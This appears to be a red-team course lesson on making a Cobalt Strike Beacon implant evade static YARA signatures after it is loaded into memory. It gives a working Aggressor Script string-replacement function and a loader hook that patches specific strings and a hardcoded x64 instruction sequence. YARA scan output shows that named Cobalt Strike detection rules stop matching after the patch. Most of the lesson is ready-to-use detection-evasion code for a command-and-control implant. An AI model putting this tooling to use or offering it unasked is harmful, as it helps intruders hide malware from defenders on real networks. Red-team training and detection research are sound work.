# Static Signatures

The previous lesson demonstrated how the raw Beacon DLL can be masked while it's appended to the loader.  However, there are many signatures that target aspects of Beacon once it's unmasked and loaded into memory.  These are typically hardcoded strings in the .rdata section, but can include parts of the .text section as well.

The runtime evasion chapter will introduce a memory obfuscation technique, where we mask Beacon's PE sections before it goes to sleep; but there's a small window of opportunity to detect Beacon right after it's been injected into memory and before this runtime memory obfuscation has kicked in.

It's therefore useful to leverage part of the loading process to modify bits of Beacon and break these static signatures.  When using Malleable C2, you would normally leverage the `stage.transform.strrep` directive to replace one string with another.  However, these directives are not processed when using a custom loader, which means we have to implement the equivalent functionality in Aggressor ourselves.

The following function can be used to replace one string with a new padded string:

```c
# ------------------------------------------------------------------
# A wrapper around strrep to pad the new string before replacing it.
# $1 = input dll
# $2 = original string
# $3 = new string
# return = the modified byte sequence
# ------------------------------------------------------------------
sub strrep_pad
{
    local ( '$input_dll $original_byte_sequence $new_byte_sequence $original_byte_sequence_length $new_byte_sequence_length $difference $padding $new_byte_sequence_padded' );

    $input_dll              = $1;
    $original_byte_sequence = $2;
    $new_byte_sequence      = $3;

    $original_byte_sequence_length = strlen ( $original_byte_sequence );
    $new_byte_sequence_length      = strlen ( $new_byte_sequence );

    if ( $new_byte_sequence_length > $original_byte_sequence_length )
    {
        warn ("Input string is too large");
        return $null;
    }

    $difference = $original_byte_sequence_length - $new_byte_sequence_length;

    if ( $difference != 0 )
    {
        $padding = "\x00" x $difference;
        $new_byte_sequence_padded = $new_byte_sequence . $padding;
    }
    else
    {
        $new_byte_sequence_padded = $new_byte_sequence;
    }

    return strrep ( $input_dll, $original_byte_sequence, $new_byte_sequence_padded );
}
```

Modify the BEACON_RDLL_GENERATE hook to replace strings in Beacon before passing it to Crystal Palace.  For example:

```c
set BEACON_RDLL_GENERATE
{
    local ( '$beacon $arch $file_path $spec $final' );

    $beacon = $2;
    $arch   = $3;

    if ( $arch eq "x86" )
    {
        warn ( "Crystal Kit is x64 only" );
        return $null;
    }

    # replace some common strings
    $beacon = strrep_pad ( $beacon, "beacon.x64.dll", "bacon.x64.dll" );
    $beacon = strrep_pad ( $beacon, "%02d/%02d/%02d", "%02d/%02d/%04d" );
    $beacon = strrep_pad ( $beacon, "%s as %s\%s: %d", "%s - %s\%s (%d)" );
    $beacon = strrep_pad ( $beacon, "\x48\x89\x5C\x24\x08\x57\x48\x83\xEC\x20\x48\x8B\x59\x10\x48\x8B\xF9\x48\x8B\x49\x08\xFF\x17\x33\xD2\x41\xB8\x00\x80\x00\x00", "\x48\x89\x5C\x24\x08\x57\x48\x83\xEC\x20\x48\x8B\x59\x10\x48\x8B\xF9\x48\x8B\x49\x08\xFF\x17\x33\xD2\x41\xB8\x01\x80\x00\x00" );

    # get path to spec file
    $file_path = getFileProper( script_resource ( "udrl" ), "loader.spec" );

    ...

    return $final;
}
```

> [!WARNING] Warning
> The new string must be of equal or shorter length than the original - it cannot be longer.

The following output is from YARA scans of two running Beacons - one with replaced strings and one without:

```
C:\Tools\yara>yara64.exe -s Windows_Trojan_CobaltStrike.yar 9420
Windows_Trojan_CobaltStrike_663fc95d 9420
0x24de23e1e64:$a: 48 89 5C 24 08 57 48 83 EC 20 48 8B 59 10 48 8B F9 48 8B 49 08 FF 17 33 D2 41 B8 00 80 00 00
Windows_Trojan_CobaltStrike_3dc22d14 9420
0x24de23f680c:$a1: %02d/%02d/%02d %02d:%02d:%02d
0x24de23f6838:$a1: %02d/%02d/%02d %02d:%02d:%02d
0x24de23f67e0:$a2: %s as %s\%s: %d

C:\Tools\yara>yara64.exe -s Windows_Trojan_CobaltStrike.yar 4136

C:\Tools\yara>
```
